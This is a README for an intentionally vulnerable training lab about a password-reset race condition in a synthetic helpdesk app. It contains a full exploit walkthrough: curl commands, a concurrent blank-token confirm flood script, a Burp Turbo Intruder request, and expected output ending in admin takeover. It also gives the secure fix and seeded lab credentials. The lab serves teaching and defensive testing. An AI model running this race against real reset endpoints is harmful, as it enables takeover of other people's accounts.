# Lab 10: Race Conditions (Password Reset NULL-Token Race)

- **Vulnerability Category**: Race Conditions (async password-reset queue + NULL token lookup)
- **Difficulty**: Intermediate
- **Tech Stack**: Python 3.12 + Flask + Gunicorn (2 workers × 24 threads) + PostgreSQL 16 + background reset worker
- **Roadmap Category**: 10 — Race Conditions
- **Docker Profile**: `race-01`
- **Product / Workspace**: OrbitDesk / Brightline Support

---

## 📖 Scenario Overview

**OrbitDesk** is a calm, modern helpdesk SaaS product used by **Brightline Support**.
The workspace has a team directory, a ticket inbox, workspace settings, and an
admin-only **Compliance & audit** page that displays a verification flag.

You have valid credentials for a low-privileged support agent:

```text
jordan.lee@brightline.support
agent123
```

The workspace administrator is **Priya Nair**, Head of Support Operations:

```text
priya.nair@brightline.support
```

Jordan cannot open `/admin/compliance` — it returns HTTP 403. However, the team
directory lists Priya's email address, and OrbitDesk's password-reset flow has
an asynchronous design flaw:

1. A forgot-password request inserts a `password_resets` row with
   **`token_hash = NULL`** and notifies a background worker.
2. The worker wakes, claims the row, generates a random token, stores its
   SHA-256 hash, and commits.
3. The confirm endpoint maps a **blank submitted token to `NULL`** and queries
   `WHERE token_hash IS NULL`.

During the queue-processing gap, a blank-token confirmation request can match
the pending row before the worker writes the real hash. Race enough blank-token
confirmations while repeatedly triggering resets, and you can set Priya's
password to a value you choose. Then sign in as the admin and read the flag on
`/admin/compliance`.

**Flag:** `FLAG{race_nu11_r3s3t_t0k3n}`

> **No real email is sent.** OrbitDesk is a synthetic lab and has no mail
> integration, so nothing arrives in an inbox. The forgot-password page/API
> returns a generic notice, while the generated reset token and link appear only
> in the reset worker's JSON log (`worker.token_generated`). See
> [Hypothetical Reset Email](#-hypothetical-reset-email-not-sent) for the exact
> link format and where to find it.

---

## 🧠 The Root Cause (Developer Mindset)

The vulnerable flow lives in `app/server.py` and `app/worker.py`.

### 1. Enqueue first, generate the token later

```python
# app/server.py — vulnerable branch of queue_password_reset()
job = PasswordReset(
    user_id=user.id,
    token_hash=None,          # token does not exist yet
    expires_at=expires_at,
)
db.add(job)
db.flush()
db.execute(
    text("SELECT pg_notify('reset_jobs', :payload)"),
    {"payload": str(job.id)},
)
db.commit()
```

The row is committed with `token_hash = NULL`. A separate worker process consumes
the notification, claims the row with `FOR UPDATE SKIP LOCKED`, generates a
token, and stores its hash:

```python
# app/worker.py — drain_pending_jobs()
job = db.scalars(
    select(PasswordReset)
    .where(
        PasswordReset.token_hash.is_(None),
        PasswordReset.used_at.is_(None),
        PasswordReset.expires_at > func.now(),
    )
    .order_by(PasswordReset.id)
    .with_for_update(skip_locked=True)
    .limit(1)
).first()

token = secrets.token_urlsafe(32)
token_hash = hashlib.sha256(token.encode()).hexdigest()
job.token_hash = token_hash
db.commit()
```

`FOR UPDATE SKIP LOCKED` is reasonable queue hygiene, but it only protects the
worker's own claim. It does not stop other sessions from **reading** the last
committed version of the row while the worker holds its lock, and the confirm
endpoint does not lock the row at all.

### 2. Blank token becomes SQL `IS NULL`

```python
# app/server.py — confirm_password_reset()
token_hash = (
    hashlib.sha256(token_clean.encode()).hexdigest() if token_clean else None
)
now = utcnow()

with SessionLocal() as db:
    stmt = (
        select(PasswordReset)
        .join(User)
        .where(
            User.email == email,
            PasswordReset.token_hash == token_hash,
            PasswordReset.used_at.is_(None),
            PasswordReset.expires_at > now,
        )
        .order_by(PasswordReset.id.desc())
        .limit(1)
    )
    reset = db.scalars(stmt).first()
```

When `token` is `""` (or whitespace), `token_hash` is `None`. SQLAlchemy renders
`PasswordReset.token_hash == None` as:

```sql
WHERE users.email = 'priya.nair@brightline.support'
  AND password_resets.token_hash IS NULL
  AND password_resets.used_at IS NULL
  AND password_resets.expires_at > now()
```

That is exactly the shape of a freshly queued reset job. With a real token, the
hash is a non-null SHA-256 digest and can only match after the worker writes it.

Once `reset` is loaded, the handler hashes the new password (scrypt, which takes
noticeable CPU time under load), updates the user row and `reset.used_at`, and
commits. Because the ORM flushes by primary key, requests that observed the
`NULL` row before the worker committed still finish the password change even if
the worker writes `token_hash` in the meantime. Several confirm requests can
match the same window and all set the same attacker-chosen password.

### 3. The race window is real, not a fake delay

There is no `sleep()` or artificial email delay in the lab. The window comes
from normal production architecture:

- the web request commits the `NULL` row and sends PostgreSQL `NOTIFY`;
- the worker receives the notification, wakes, selects a row, generates a
  token, hashes it, and commits;
- confirm requests compete for database connections and Gunicorn threads while
  that happens.

Because the reset endpoint invalidates older unused rows on each new request,
repeated trigger requests keep creating fresh `NULL` rows. The exploit script
sustains a confirm flood and fires triggers every 60 ms by default so some
confirm requests land in the gap.

---

## ⏱️ Race Timeline

```text
t0  Attacker: POST /api/password-reset/request  (email=priya...)
t1  App:      INSERT password_resets (token_hash = NULL), pg_notify, COMMIT
t2  Worker:   NOTIFY received; SELECT ... token_hash IS NULL FOR UPDATE SKIP LOCKED
t3  Attacker: POST /api/password-reset/confirm  (token="", new password)
              SELECT ... WHERE token_hash IS NULL  -> pending row found
t4  Worker:   token=..., token_hash=sha256(token); UPDATE; COMMIT
t5  App:      UPDATE users SET password_hash=new; UPDATE password_resets used_at; COMMIT
              -> HTTP 200 {"ok": true, "message": "Password updated..."}
```

The attacker does not need to know the real token, read the email, or predict
the worker output. Any blank-token confirmation that reads the pending row while
`token_hash` is still `NULL` wins the race.

---

## 📚 Real-World Background

This lab models a class of race-condition bugs that appear when password-reset
or verification workflows mix synchronous lookups with asynchronous token
issuance and nullable database columns:

- **Time-of-check / time-of-use gaps** between reading a reset record and
  consuming it.
- **Nullable token columns** where an empty/omitted request value is converted
  to `NULL` by application code or an ORM.
- **Non-atomic consumption** where multiple requests can act on the same reset
  row before it is marked used.
- **Missing before-state locks** on the confirmation path, even when the
  background job queue uses locks correctly.

Concurrency bugs like this are easy to miss in code review because every single
request looks “normal” in isolation and the bug only appears under overlapping
requests. Tools such as Burp Suite's **Turbo Intruder** and its last-byte
synchronization (`Engine.BURP2`) are commonly used to widen or synchronize race
windows against real applications. In this lab the worker's queue latency gives
a natural window that can be hit with ordinary concurrent HTTP workers, and the
same lab can also be solved from Burp with the included Turbo Intruder script.

---

## ⚡ Exploitation Walkthrough (Hacker Mindset)

### Step 1: Explore OrbitDesk

Open `http://127.0.0.1:8081` in a browser or use the API. Sign in as the demo
support agent, Jordan:

```bash
curl -i -c agent.cookies \
  -X POST http://127.0.0.1:8081/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"jordan.lee@brightline.support","password":"agent123"}'
```

Check the profile/permissions:

- `GET /app` — Jordan's support overview.
- `GET /app/tickets` — seeded ticket queue with filter chips.
- `GET /app/team` — team directory revealing
  `priya.nair@brightline.support` with the **Admin** role.
- `GET /app/settings` — workspace settings page.
- `GET /admin/compliance` — returns **403** for Jordan.

```bash
curl -i -b agent.cookies http://127.0.0.1:8081/admin/compliance
# HTTP/1.1 403 FORBIDDEN ... "Admin access required"
```

### Step 2: Confirm the forgot-password behavior

Request a password reset for Priya:

```bash
curl -i -X POST http://127.0.0.1:8081/api/password-reset/request \
  -H 'Content-Type: application/json' \
  -d '{"email":"priya.nair@brightline.support"}'
```

The endpoint returns `202` with a deliberately generic message:

```json
{
  "ok": true,
  "message": "If an account exists for that email, a password reset link has been sent."
}
```

The same generic message is shown by the `/forgot-password` form:

> If an account exists for that email, a password reset link has been sent. For
> security, we don't reveal whether an email is registered.

The lab does **not** send email and does **not** expose the generated token in
the web response. The worker logs the generated token and reset link on the
server for lab observability only (`email_delivered: false`).

To see the link that a real deployment would have emailed, inspect the worker
log after requesting the reset:

```bash
docker compose --env-file .env --profile race-01 logs race01-worker \
  | grep 'worker.token_generated'
```

The event contains both `token` and `reset_link`:

```json
{
  "event": "worker.token_generated",
  "email": "priya.nair@brightline.support",
  "token": "<43-character-token>",
  "reset_link": "/reset-password?email=priya.nair%40brightline.support&token=<43-character-token>",
  "email_delivered": false
}
```

The token is generated with `secrets.token_urlsafe(32)` (43 URL-safe
characters) and expires after 30 minutes. To simulate the victim opening the
email link, prepend the lab URL to `reset_link`, for example
`http://127.0.0.1:8081/reset-password?email=priya.nair%40brightline.support&token=<43-character-token>`.
Each reset request invalidates earlier unused rows and produces a new token, so
always use the latest `worker.token_generated` entry.

### Step 3: Observe the vulnerable database state (optional)

If you watch the JSON logs (see [Full-Visibility Logging](#-full-visibility-logging)),
you can see the `NULL` row and the blank-token lookup:

```json
{"event":"password_reset.queued_pending_token","reset_id":1,"email":"priya.nair@brightline.support","token_hash":null,"email_delivered":false}
{"event":"password_reset.confirm_lookup","email":"priya.nair@brightline.support","token":"","token_hash":null,"found":true,"reset_id":1,"reset_token_hash":null}
```

Without concurrency, a confirm request usually arrives either too early (before
the row commits) or too late (after the worker stores a non-null hash), and the
server returns:

```json
{"ok": false, "error": "Invalid or expired reset link."}
```

The exploit is to keep blank-token confirms in flight continuously while
creating fresh pending reset rows.

### Step 4: Run the automated exploit

```bash
python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

The script performs:

1. `GET /healthz` — checks the product, mode, database, and reset-worker
   heartbeat (`worker_ready`).
2. Signs in as Jordan and verifies `/admin/compliance` is 403 with no flag.
3. Confirms `/app/team` reveals `priya.nair@brightline.support`.
4. Starts 24 concurrent blank-token confirm workers against
   `/api/password-reset/confirm` with `token: ""` and the new password
   `OrbitDesk!Race2026`.
5. Sends up to 20 reset triggers to `/api/password-reset/request` at
   `0.06s` intervals while the flood is active.
6. On an HTTP 200 blank-token confirm, signs in as Priya with the new password
   and opens `/admin/compliance` to read the flag.

Expected vulnerable output:

```text
[*] OrbitDesk workspace='Brightline Support' mode='vulnerable' database=True worker_ready=True
[+] Signed in as support agent jordan.lee@brightline.support.
[+] Agent session receives HTTP 403 on /admin/compliance (flag hidden).
[+] Team directory reveals the workspace admin: priya.nair@brightline.support.
[*] Starting 24 concurrent blank-token confirm workers and 20 reset triggers for priya.nair@brightline.support
[*] Race progress: 73 confirms sent, 73 rejected, 0 matched
[*] Race finished: 3 reset requests accepted (0 errors), 116 confirm requests, 109 rejected, 7 successful, 0 transport errors
[!] Blank-token confirm request succeeded during the queue window (worker thread 0).
[+] Signed in as workspace admin priya.nair@brightline.support with the new password.
[!] Admin-only compliance page returned the flag: FLAG{race_nu11_r3s3t_t0k3n}
[+] Test PASSED in vulnerable mode.
```

The exact request counts vary per run. The trigger loop stops as soon as a
confirm worker wins (or after `--attempts`), then the script waits `--grace`
seconds for a winner.

Tuning options:

| Flag | Default | Purpose |
|---|---|---|
| `--url` | `http://127.0.0.1:8081` | Lab base URL |
| `--expected-mode` | none | Assert `vulnerable` or `secure` from `/healthz` |
| `--basic-auth` | none | Nginx Basic Auth credentials as `user:password` |
| `--threads` | `24` | Concurrent blank-token confirm workers |
| `--attempts` | `20` | Maximum reset trigger requests |
| `--interval` | `0.06` | Delay between reset triggers (seconds) |
| `--grace` | `0.8` | Extra confirm flood time after the last trigger |
| `--new-password` | `OrbitDesk!Race2026` | New admin password set during the race |
| `--timeout` | `10` | Per-request HTTP timeout (seconds) |

If a run misses the window, retry or widen the flood, for example:

```bash
python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url http://127.0.0.1:8081 --expected-mode vulnerable \
  --threads 32 --attempts 30 --interval 0.04 --grace 1.5
```

### Step 5: Verify the takeover manually

After a successful race, sign in as Priya with the raced password:

```bash
curl -i -c admin.cookies \
  -X POST http://127.0.0.1:8081/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"priya.nair@brightline.support","password":"OrbitDesk!Race2026"}'

curl -s -b admin.cookies http://127.0.0.1:8081/admin/compliance | grep -o 'FLAG{[^}]*}'
# FLAG{race_nu11_r3s3t_t0k3n}
```

In the browser, sign in as `priya.nair@brightline.support` with
`OrbitDesk!Race2026`, open **Compliance & audit** from the sidebar, and copy the
workspace verification token.

### Step 6: Solve the race with Burp Turbo Intruder

The lab includes a ready-to-use Turbo Intruder script:
`labs/10-race-conditions/race-01-reset-token-null/turbo_intruder.py`.

1. Start the lab in vulnerable mode and proxy your browser through Burp.
2. In Burp Repeater, create a request to the confirm endpoint:

   ```http
   POST /api/password-reset/confirm HTTP/1.1
   Host: 127.0.0.1:8081
   Content-Type: application/json
   Content-Length: 89

   {"email":"priya.nair@brightline.support","token":"","password":"OrbitDesk!Race2026"}
   ```

3. Right-click the request in Repeater → **Extensions** → **Turbo Intruder**
   → **Send to Turbo Intruder**.
4. Replace the script editor contents with `turbo_intruder.py` from this lab
   folder.
5. Click **Attack** and wait for the run to finish.

How the script works:

- It clones the Repeater request twice: once as the blank-token confirm flood
  and once as a reset trigger for `/api/password-reset/request`.
- It queues `WAVES = 14` waves; each wave contains one trigger request followed
  by `CONFIRMS_PER_WAVE = 36` confirm requests, released together through a
  gate.
- Requests use 30 concurrent connections and `Engine.BURP2` last-byte
  synchronization when available.
- Trigger requests are interleaved throughout the confirm flood so fresh
  `NULL` reset rows appear while confirmations are in flight.
- In Turbo Intruder's results table, look for a confirm request with **HTTP 200**
  and body containing `"ok":true` / `"Password updated"`. The script prints
  `[!] WIN: blank-token confirm returned HTTP 200` when it sees one.

Then sign in as `priya.nair@brightline.support` / `OrbitDesk!Race2026` and open
`/admin/compliance`. If the first run does not produce a 200, increase
`CONFIRMS_PER_WAVE` or `WAVES` and attack again (and reset the lab database).

### Step 7: Verify secure mode blocks the race

Set `MODE=secure` in `.env`, reset the lab (important because the vulnerable run
changed Priya's password), and run:

```bash
make reset LAB=race-01
python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

Expected secure output:

```text
[*] OrbitDesk workspace='Brightline Support' mode='secure' database=True worker_ready=True
[+] Signed in as support agent jordan.lee@brightline.support.
[+] Agent session receives HTTP 403 on /admin/compliance (flag hidden).
[+] Team directory reveals the workspace admin: priya.nair@brightline.support.
[*] Starting 24 concurrent blank-token confirm workers and 20 reset triggers for priya.nair@brightline.support
[*] Race progress: 198 confirms sent, 198 rejected, 0 matched
...
[*] Race finished: 20 reset requests accepted (0 errors), 1981 confirm requests, 1981 rejected, 0 successful, 0 transport errors
[+] All 1981 confirm attempts were rejected during the race.
[+] Original admin password is unchanged after the race.
[+] Legitimate admin session still reaches the compliance flag: FLAG{race_nu11_r3s3t_t0k3n}
[+] The raced password is rejected by the login endpoint.
[+] Normal forgot-password flow still shows the generic notice.
[+] Test PASSED in secure mode.
```

---

## 📧 Hypothetical Reset Email (Not Sent)

OrbitDesk does not integrate with an email delivery service, so **no email is
actually sent in this lab**. There is no mailbox to check and no reset link
appears in the HTTP response. The text below only shows what a real production
deployment would send, and how to exercise the legitimate reset flow when
studying the lab:

```text
From: OrbitDesk <no-reply@orbitdesk.example>
To: priya.nair@brightline.support
Subject: Reset your OrbitDesk password

Hi Priya,

We received a request to reset the password for your OrbitDesk account in the
Brightline Support workspace.

Choose a new password using this link (valid for 30 minutes):

http://localhost:8081/reset-password?email=priya.nair%40brightline.support&token=<43-character-token>

If you did not request a password reset, you can ignore this email.

— OrbitDesk Security
```

Where to find the real link locally: every reset request produces a
`worker.token_generated` JSON log line containing the actual `token` and
`reset_link`. The worker does not deliver it (`email_delivered: false`); it only
records the link so you can copy it from the logs:

```bash
# Request a reset for Priya, then read the latest worker event
docker compose --env-file .env --profile race-01 logs race01-worker \
  | grep 'worker.token_generated' | tail -n 1
```

Prepend `http://127.0.0.1:8081` to the logged `reset_link` (or build the URL
from the logged `token`) to open the reset page as if you had clicked the email
link:

```text
http://127.0.0.1:8081/reset-password?email=priya.nair%40brightline.support&token=1pfr38CoJ5FSEEWszz9cBTuz_srSSOERz6MGelMuaho
```

The token above is only an example from a previous run and is no longer valid —
always use the token from your own latest worker log. The token is a one-time
43-character `secrets.token_urlsafe(32)` value that expires after 30 minutes.

The attacker does not need this email or token to exploit the race. The
`/reset-password` page accepts `email` and `token` query parameters so the
legitimate flow can be exercised manually from the worker logs when studying the
lab.

---

## 🪵 Full-Visibility Logging

This lab is the first implementation of the shared logging standard in
`shared/python/lab_logging.py` (documented in `shared/README.md`). Every service
emits one JSON object per line with full visibility for lab analysis:

- **HTTP** (`race01-app`): `http.request` and `http.response` include method,
  path, remote address, headers, raw body, form/JSON data, Flask session data,
  status, duration, response headers, and response body (dynamic routes).
- **Auth & business events**: login attempts include the raw password and
  password hash; reset events log raw submitted tokens/passwords, generated
  tokens, token hashes, reset links, invalidation counts, worker claims, and
  completion details.
- **SQLAlchemy** (`race01-app`, `race01-worker`): `db.connect`, `db.query`,
  `db.commit`, `db.rollback`, `db.disconnect` with full SQL, bound parameters,
  duration, and row counts. Set `LOG_SQL=0` to turn off query events.
- **PostgreSQL** (`race01-db`): `log_statement=all`, `log_connections=on`,
  `log_disconnections=on`, `log_duration=on`, and unrestricted parameter
  logging (`log_parameter_max_length=-1`,
  `log_parameter_max_length_on_error=-1`).

Useful event sequence for a legitimate reset:

```json
{"event":"password_reset.queued_pending_token","reset_id":2,"email":"priya.nair@brightline.support","token_hash":null,"notify_payload":"2","email_delivered":false}
{"event":"password_reset.request_transaction_committed","reset_id":2,"token_hash":null}
{"event":"worker.job_claimed","reset_id":2,"email":"priya.nair@brightline.support","token_hash":null}
{"event":"worker.token_generated","reset_id":2,"token":"1pfr38CoJ5FSEEWszz9cBTuz_srSSOERz6MGelMuaho","token_hash":"d685918b8f...","reset_link":"/reset-password?email=priya.nair%40brightline.support&token=1pfr38CoJ5FSEEWszz9cBTuz_srSSOERz6MGelMuaho","email_delivered":false}
{"event":"worker.job_completed","reset_id":2,"duration_ms":14.2,"processed_this_drain":1}
{"event":"http.request","path":"/api/password-reset/confirm","body":"{\"email\": \"priya.nair@brightline.support\", \"token\": \"\", \"password\": \"OrbitDesk!Race2026\"}",...}
{"event":"password_reset.confirm_lookup","email":"priya.nair@brightline.support","token":"","token_hash":null,"found":true,"reset_id":2,"reset_token_hash":null}
{"event":"db.query","sql":"SELECT password_resets.id, ... FROM password_resets JOIN users ... WHERE users.email = %(email_1)s ... AND password_resets.token_hash IS NULL ...","parameters":{"email_1":"priya.nair@brightline.support",...}}
{"event":"password_reset.completed","user_id":1,"email":"priya.nair@brightline.support","name":"Priya Nair","role":"admin","reset_id":2,"password":"OrbitDesk!Race2026","old_password_hash":"scrypt:...","new_password_hash":"scrypt:...","source":"api"}
```

During a race the logs become very large (every confirm request and SQL
statement is recorded). Useful inspection commands:

```bash
# App request/response and reset events
make logs LAB=race-01

# Follow only the reset worker
docker compose --env-file .env --profile race-01 logs -f race01-worker

# Look for race winners and completed password changes
docker compose --env-file .env --profile race-01 logs race01-app | grep -E 'password_reset.completed|api.password_reset_confirm_response'

# Raw SQL and parameters from PostgreSQL
docker compose --env-file .env --profile race-01 logs race01-db | grep -E 'token_hash|password_resets'
```

Environment controls:

| Variable | Default | Effect |
|---|---|---|
| `LOG_LEVEL` | `INFO` | Python log level for the JSON logger |
| `LOG_SQL` | `1` | Set `0` to suppress SQLAlchemy `db.query` events |
| `LOG_BODY_LIMIT` | `65536` | Maximum response body bytes recorded per request |
| `SERVICE_NAME` | compose service | Label included on every log line |

> ⚠️ **Lab-only warning:** This logging intentionally records raw passwords,
> tokens, session cookies, headers, and SQL parameters without redaction.
> Never reuse this logging configuration for real credentials or production
> customer data.

---

## 🛡️ How to Fix (The Secure Solution)

Switch `.env` to `MODE=secure`, reset the lab volume, and rebuild:

```bash
# Edit .env: MODE=secure
make reset LAB=race-01
```

The secure implementation in `app/server.py` makes four changes.

### 1. Generate the token and hash before inserting the row

```python
if MODE == "secure":
    token = secrets.token_urlsafe(32)
    token_hash = hashlib.sha256(token.encode()).hexdigest()
    job = PasswordReset(
        user_id=user.id,
        token_hash=token_hash,      # never NULL, even for a pending job
        expires_at=expires_at,
    )
    db.add(job)
    db.flush()
```

There is no queued state with `token_hash = NULL` for a blank token to match.
The worker still runs and reports heartbeats, but it has no pending `NULL` jobs
to claim.

### 2. Reject blank tokens before touching the database

```python
if MODE == "secure" and not token_clean:
    return False, "Invalid or expired reset link."
```

An empty string, whitespace-only token, or missing token never reaches the SQL
query.

### 3. Require a non-null hash and lock the row during consumption

```python
if MODE == "secure":
    stmt = stmt.where(PasswordReset.token_hash.is_not(None)).with_for_update()
reset = db.scalars(stmt).first()
```

The `FOR UPDATE` lock makes consumption of a matching row serialized: two
concurrent confirmations cannot both consume the same reset row. Combined with
the non-null token hash and the one-time `used_at` check, each valid token can
be used once.

### 4. Keep generic responses and add production hardening

The secure flow still shows the same generic forgot-password notice and rejects
invalid tokens with the same “Invalid or expired reset link.” message. In a real
deployment, add defense in depth:

- Rate-limit reset requests and confirm attempts per account and per IP.
- Reject missing/blank tokens at the schema or API boundary before business
  logic.
- Use a single atomic `UPDATE ... WHERE token_hash = ... AND used_at IS NULL
  RETURNING ...` or row lock for reset consumption.
- Invalidate active sessions after a password change.
- Monitor spikes in reset requests and blank-token confirm attempts.
- Keep token hashes non-null at the database level (`NOT NULL`) and never use
  nullable token columns as a proxy for queue state; use an explicit job status
  column instead.

---

## 🚀 Running and Testing the Lab

### Start and run the exploit

```bash
make up LAB=race-01
make test LAB=race-01
```

Or run the verifier directly:

```bash
python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

### Test secure mode

```bash
# Set MODE=secure in .env, then:
make reset LAB=race-01

python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

`make reset LAB=race-01` removes the PostgreSQL volume and rebuilds the stack,
which reseeds the accounts. Always reset after a vulnerable-mode exploit or when
switching modes, because the exploit changes Priya's password in the database
and `init_db.py` only seeds an empty database.

### Standalone compose file

The lab also ships a self-contained compose file that builds from the repository
root so it can copy `shared/python/lab_logging.py`:

```bash
cd labs/10-race-conditions/race-01-reset-token-null
docker compose -f docker-compose.lab.yml up --build -d
```

It exposes the app on `http://127.0.0.1:8081` (override with `PORT`), and
supports the same `MODE` values. Tear it down with:

```bash
docker compose -f docker-compose.lab.yml down -v
```

### Testing behind Nginx Basic Auth

If the public VPS deployment is fronted by Nginx with HTTP Basic Auth, pass the
credentials to the verifier:

```bash
python labs/10-race-conditions/race-01-reset-token-null/exploit.py \
  --url https://labwork.studynp.com \
  --basic-auth student:password \
  --expected-mode vulnerable
```

Test against `http://127.0.0.1:8081` on the VPS when you want to bypass the
reverse proxy.

---

## 🏗️ Architecture & Ports

```text
Browser / exploit.py / Turbo Intruder
                |
                | HTTP :8081
                v
       race01-app  (Flask + Gunicorn, 2 workers × 24 threads)
          |    \
          |     \ LISTEN/NOTIFY on 'reset_jobs' (PostgreSQL)
          |      v
          |   race01-worker  (reset token generator + heartbeat)
          |      |
          +------+------+
                 |
                 v
          race01-db  (PostgreSQL 16, internal only, log_statement=all)
```

| Service | Container (root profile) | Internal Port | Host Port | Role |
|---|---|---|---|---|
| OrbitDesk web app | `labwork-race01-app-1` | 5000 | **8081** | Landing page, auth, reset endpoints, app/admin pages |
| Reset worker | `labwork-race01-worker-1` | none | none | Claims queued NULL-token rows, generates tokens, stores hashes, updates heartbeat |
| PostgreSQL | `labwork-race01-db-1` | 5432 | none | Users, tickets, password resets, worker state, full SQL logging |

The app container healthcheck calls `/healthz`; `worker_ready` becomes `true`
when the worker heartbeat in `worker_state` is fresh (within 5 seconds). The
worker image inherits the HTTP healthcheck from the shared Dockerfile, so the
worker service disables that healthcheck in compose.

| Seeded account | Email | Password | Role |
|---|---|---|---|
| Jordan Lee | `jordan.lee@brightline.support` | `agent123` | Support Agent (demo attacker) |
| Priya Nair | `priya.nair@brightline.support` | `BrightlineAdmin!2026` | Head of Support Operations (admin) |
| Maya Patel | `maya.patel@brightline.support` | `Agent!Patel2026` | Senior Support Agent |
| Theo Bennett | `theo.bennett@brightline.support` | `Agent!Bennett2026` | Escalations Specialist |

---

## 📁 Lab Layout

```text
labs/10-race-conditions/race-01-reset-token-null/
├── README.md                      # This dual-perspective lab guide
├── exploit.py                     # Concurrent race verifier (vulnerable & secure)
├── turbo_intruder.py              # Burp Turbo Intruder race script
├── docker-compose.lab.yml         # Standalone stack (builds from repo root)
└── app/
    ├── Dockerfile                 # Copies shared/python/lab_logging.py into image
    ├── entrypoint.sh              # Seed DB, then Gunicorn 2 workers × 24 threads
    ├── requirements.txt           # Flask, gunicorn, SQLAlchemy, psycopg
    ├── config.py                  # Product seed data, credentials, flag, env settings
    ├── db.py                      # Engine pool + ORM models + SQL logging hooks
    ├── init_db.py                 # Schema creation and synthetic seeding
    ├── logging_setup.py           # Configures shared JSON logger
    ├── server.py                  # OrbitDesk routes, vulnerable/secure reset logic
    ├── worker.py                  # LISTEN/NOTIFY + FOR UPDATE SKIP LOCKED worker
    ├── static/
    │   ├── style.css              # Warm coral + deep navy OrbitDesk UI
    │   └── app.js                 # Filter chips, copy buttons, mobile sidebar
    └── templates/
        ├── public_base.html       # Public shell
        ├── landing.html           # OrbitDesk marketing page
        ├── login.html             # Sign-in page with demo credentials
        ├── forgot_password.html   # Forgot-password form + generic notice
        ├── reset_password.html    # Reset link / token form
        ├── 403.html               # Agent blocked from admin compliance
        ├── app_base.html          # Authenticated app shell
        ├── partials/sidebar.html  # Workspace navigation
        ├── partials/topbar.html   # Mobile toggle, mode pill, avatar
        ├── dashboard.html         # Overview with seeded ticket stats
        ├── tickets.html           # Ticket inbox with filters
        ├── team.html              # Team directory (reveals admin email)
        ├── settings.html          # Workspace settings
        └── admin_compliance.html  # Admin-only flag page
```

Shared logging files:

```text
shared/
├── README.md                      # Full-visibility logging standard
└── python/
    └── lab_logging.py             # JSON logging, HTTP middleware, SQLAlchemy hooks
```

---

## 🎯 Learning Outcomes

- Why nullable token columns combined with async token generation create a
  time-of-check / time-of-use race condition.
- How `token == None` becomes SQL `IS NULL` and can match a queued reset row.
- Why locking the background worker's claim (`FOR UPDATE SKIP LOCKED`) does not
  protect a separate confirmation lookup that neither validates blank tokens nor
  locks the row.
- How to exploit a narrow window with concurrent HTTP workers and repeated reset
  triggers, and how to use Burp Turbo Intruder for the same race.
- How to verify an exploit end-to-end: agent permissions, race win, admin login,
  flag retrieval, and a positive/negative control in `MODE=secure`.
- How to fix the vulnerability with synchronous token issuance, input validation,
  non-null token constraints, and atomic row-locked consumption.
- How full-visibility structured logging across app, worker, HTTP, and PostgreSQL
  makes race conditions observable while keeping synthetic lab secrets separate
  from production practice.
